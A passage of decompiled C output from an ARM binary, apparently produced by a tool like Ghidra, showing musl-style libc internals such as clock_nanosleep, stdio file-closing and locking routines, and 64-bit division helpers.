  param_1[7] = 0;
  param_1[5] = 0;
  if ((uVar1 & 4) != 0) {
    *param_1 = uVar1 | 0x20;
    return 0xffffffff;
  }
  uVar1 = uVar1 & 0x10;
  if (uVar1 != 0) {
    uVar1 = 0xffffffff;
  }
  param_1[2] = param_1[0xb] + param_1[0xc];
  param_1[1] = param_1[0xb] + param_1[0xc];
  return uVar1;
}

// ---- __clock_nanosleep @ 000218a0 ----

int __clock_nanosleep(uint *param_1,uint *param_2,uint *param_3,int *param_4)

{
  int iVar1;
  undefined4 uVar2;
  uint *puVar3;
  uint *puVar4;
  int *piVar5;
  uint unaff_r4;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  uint local_38;
  uint local_34;
  uint local_30;
  int local_2c;
  
  if (param_1 == (uint *)0x3) {
    return 0x16;
  }
  uVar6 = *param_3;
  uVar7 = param_3[1];
  uVar8 = param_3[2];
  bVar9 = uVar7 + (0x7fffffff < uVar6) == 0;
  if (bVar9) {
    unaff_r4 = uVar6;
  }
  puVar4 = &local_38;
  if (!bVar9) {
    local_2c = (int)uVar8 >> 0x1f;
    local_38 = uVar6;
    local_34 = uVar7;
    local_30 = uVar8;
    iVar1 = __syscall_cp(DAT_000219cc,param_1,param_2,puVar4,param_4,0,0);
    if (iVar1 != -0x26) goto LAB_00021918;
    unaff_r4 = 0x7fffffff - ((int)uVar7 >> 0x1f);
  }
  uVar2 = DAT_000219d0;
  puVar3 = param_2;
  if (param_1 == (uint *)0x0 && param_2 == (uint *)0x0) {
    uVar2 = 0xa2;
    param_1 = puVar4;
    puVar3 = puVar4;
    puVar4 = (uint *)0x0;
  }
  local_38 = unaff_r4;
  local_34 = uVar8;
  iVar1 = __syscall_cp(uVar2,param_1,puVar3,puVar4,puVar4,0,0);
  piVar5 = param_4;
  if (param_4 != (int *)0x0) {
    piVar5 = (int *)0x1;
  }
  if (iVar1 != -4) {
    piVar5 = (int *)0x0;
  }
  if ((piVar5 != (int *)0x0) && (((uint)param_2 & 1) == 0)) {
    *param_4 = local_38 + (uVar6 - unaff_r4);
    param_4[1] = (uVar7 - (((int)unaff_r4 >> 0x1f) + (uint)(uVar6 < unaff_r4))) +
                 ((int)local_38 >> 0x1f) + (uint)CARRY4(local_38,uVar6 - unaff_r4);
    param_4[2] = local_34;
  }
LAB_00021918:
  return -iVar1;
}

// ---- close_file @ 000219d4 ----

void close_file(int param_1,undefined4 param_2)

{
  int iVar1;
  
  if (param_1 != 0) {
    iVar1 = param_1;
    if (-1 < *(int *)(param_1 + 0x4c)) {
      __lockfile();
    }
    if (*(int *)(param_1 + 0x14) != *(int *)(param_1 + 0x1c)) {
      (**(code **)(param_1 + 0x24))(param_1,0,0,*(code **)(param_1 + 0x24),iVar1,param_2);
    }
    if (*(int *)(param_1 + 4) != *(int *)(param_1 + 8)) {
      iVar1 = *(int *)(param_1 + 4) - *(int *)(param_1 + 8);
      (**(code **)(param_1 + 0x28))(param_1,*(code **)(param_1 + 0x28),iVar1,iVar1 >> 0x1f,1);
    }
  }
  return;
}

// ---- __stdio_exit_needed @ 00021a44 ----

void __stdio_exit_needed(void)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  
  piVar1 = (int *)__ofl_lock();
  iVar2 = DAT_00021aa4 + 0x21a5c;
  for (iVar3 = *piVar1; iVar3 != 0; iVar3 = *(int *)(iVar3 + 0x38)) {
    close_file(iVar3);
  }
  close_file(**(undefined4 **)(iVar2 + DAT_00021aa8));
  close_file(**(undefined4 **)(iVar2 + DAT_00021aac));
  close_file(**(undefined4 **)(iVar2 + DAT_00021ab0));
  return;
}

// ---- __ofl_lock @ 00021ab4 ----

int __ofl_lock(void)

{
  __lock(DAT_00021ad0 + 0x21ac4);
  return (int)&DAT_00021ad0 + DAT_00021ad4;
}

// ---- a_cas @ 00021ad8 ----

int a_cas(int *param_1,int param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  
  puVar1 = (undefined4 *)(DAT_00021b20 + 0x21af4);
  do {
    uVar2 = (*(code *)*puVar1)(param_2,param_3,param_1);
    param_3 = (undefined4)((ulonglong)uVar2 >> 0x20);
    if ((int)uVar2 == 0) {
      return param_2;
    }
  } while (param_2 == *param_1);
  return *param_1;
}

// ---- __lockfile @ 00021b24 ----

undefined4 __lockfile(int param_1)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  uint extraout_r3;
  uint uVar4;
  
  iVar1 = (**(code **)(DAT_00021be8 + 0x21b3c))();
  uVar4 = *(uint *)(iVar1 + -0x60);
  if ((extraout_r3 & 0xbfffffff) == uVar4) {
    return 0;
  }
  param_1 = param_1 + 0x4c;
  iVar1 = a_cas(param_1,0,uVar4);
  if (iVar1 != 0) {
    while (uVar3 = a_cas(param_1,0,uVar4 | 0x40000000), uVar3 != 0) {
      if ((((uVar3 & 0x40000000) != 0) ||
          (uVar2 = a_cas(param_1,uVar3,uVar3 | 0x40000000), uVar2 == uVar3)) &&
         (software_interrupt(0), param_1 == -0x26)) {
        software_interrupt(0);
      }
    }
  }
  return 1;
}

// ---- __aeabi_ldivmod @ 00021bec ----

int __aeabi_ldivmod(int param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  UDItype UVar2;
  UDItype local_8;
  
  if (param_4 == 0 && param_3 == 0) {
    if (param_2 < 0) {
      param_2 = -0x80000000;
      param_1 = 0;
    }
    else if (param_2 != 0 || param_1 != 0) {
      param_2 = 0x7fffffff;
      param_1 = -1;
    }
    iVar1 = __aeabi_idiv0(param_1,param_2);
    return iVar1;
  }
  if (-1 < param_2) {
    if (param_4 < 0) {
      UVar2 = __udivmoddi4(CONCAT44(param_2,param_1),
                           CONCAT44(-param_4 - (uint)(param_3 != 0),-param_3),&local_8);
      return -(int)UVar2;
    }
    UVar2 = __udivmoddi4(CONCAT44(param_2,param_1),CONCAT44(param_4,param_3),&local_8);
    return (int)UVar2;
  }
  iVar1 = -param_2 - (uint)(param_1 != 0);
  if (param_4 < 0) {
    UVar2 = __udivmoddi4(CONCAT44(iVar1,-param_1),CONCAT44(-param_4 - (uint)(param_3 != 0),-param_3)
                         ,&local_8);
    return (int)UVar2;
  }
  UVar2 = __udivmoddi4(CONCAT44(iVar1,-param_1),CONCAT44(param_4,param_3),&local_8);
  return -(int)UVar2;
}

// ---- __aeabi_uldivmod @ 00021cc0 ----

undefined4 __aeabi_uldivmod(int param_1,int param_2,int param_3,int param_4)

{
  undefined4 uVar1;
  UDItype UVar2;
  UDItype local_8;
  
  if (param_4 != 0 || param_3 != 0) {
    UVar2 = __udivmoddi4(CONCAT44(param_2,param_1),CONCAT44(param_4,param_3),&local_8);
    return (int)UVar2;
  }
  if (param_2 != 0 || param_1 != 0) {
    param_2 = -1;
    param_1 = -1;
  }
  uVar1 = __aeabi_idiv0(param_1,param_2);
  return uVar1;
}

// ---- __udivmoddi4 @ 00021cfc ----

UDItype __udivmoddi4(UDItype n,UDItype d,UDItype *rp)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  bool bVar15;
  
  uVar3 = (uint)(d >> 0x20);
  uVar10 = (uint)d;
  uVar4 = (uint)(n >> 0x20);
  uVar1 = (uint)n;
  if (uVar3 < uVar4 || uVar4 - uVar3 < (uint)(uVar10 <= uVar1)) {
    if (uVar3 == 0) {
      iVar6 = LZCOUNT(uVar10) + 0x20;
    }
    else {
      iVar6 = LZCOUNT(uVar3);
    }
    if (uVar4 == 0) {
      iVar2 = LZCOUNT(uVar1) + 0x20;
    }
    else {
      iVar2 = LZCOUNT(uVar4);
    }
    uVar7 = iVar6 - iVar2;
    uVar9 = uVar7 - 0x20;
    uVar8 = 0x20 - uVar7;
    uVar5 = uVar3 << (uVar7 & 0xff) | uVar10 << (uVar9 & 0xff) | uVar10 >> (uVar8 & 0xff);
    uVar10 = uVar10 << (uVar7 & 0xff);
    if (uVar5 < uVar4 || uVar4 - uVar5 < (uint)(uVar10 <= uVar1)) {
      uVar3 = 1 << (uVar9 & 0xff) | 1U >> (uVar8 & 0xff);
      n = CONCAT44(uVar4 - (uVar5 + (uVar1 < uVar10)),uVar1 - uVar10);
      uVar1 = 1 << (uVar7 & 0xff);
    }
    else {
      uVar1 = 0;
      uVar3 = uVar1;
    }
    if (uVar7 != 0) {
      uVar4 = uVar10 >> 1 | uVar5 << 0x1f;
      uVar5 = uVar5 >> 1;
      uVar10 = uVar7;
      do {
        while( true ) {
          uVar13 = (uint)(n >> 0x20);
          uVar14 = (uint)n;
          if (uVar5 < uVar13 || uVar13 - uVar5 < (uint)(uVar4 <= uVar14)) break;
          uVar12 = uVar14 * 2;
          uVar14 = uVar13 * 2 + (uint)CARRY4(uVar14,uVar14);
          n = CONCAT44(uVar14,uVar12);
          uVar10 = uVar10 - 1;
          if (uVar10 == 0) goto LAB_00021de0;
        }
        uVar11 = uVar14 - uVar4;
        uVar12 = uVar11 * 2 + 1;
        uVar14 = (uVar13 - (uVar5 + (uVar14 < uVar4))) * 2 + (uint)CARRY4(uVar11,uVar11) +
                 (uint)(0xfffffffe < uVar11 * 2);
        n = CONCAT44(uVar14,uVar12);
        uVar10 = uVar10 - 1;
      } while (uVar10 != 0);
LAB_00021de0:
      bVar15 = CARRY4(uVar1,uVar12);
      uVar5 = uVar1 + uVar12;
      uVar13 = uVar12 >> (uVar7 & 0xff) | uVar14 << (uVar8 & 0xff) | uVar14 >> (uVar9 & 0xff);
      uVar4 = uVar14 >> (uVar7 & 0xff);
      n = CONCAT44(uVar4,uVar13);
      uVar10 = uVar13 << (uVar7 & 0xff);
      uVar1 = uVar5 - uVar10;
      uVar3 = (uVar3 + uVar14 + (uint)bVar15) -
              ((uVar4 << (uVar7 & 0xff) | uVar13 << (uVar9 & 0xff) | uVar13 >> (uVar8 & 0xff)) +
              (uint)(uVar5 < uVar10));
    }
  }
  else {
    uVar1 = 0;
    uVar3 = uVar1;
  }
  if (rp != (UDItype *)0x0) {
    *rp = n;
  }
  return CONCAT44(uVar3,uVar1);
}

// ---- _fini @ 00021e1c ----

undefined4 _fini(undefined4 param_1)

{
  return param_1;
}
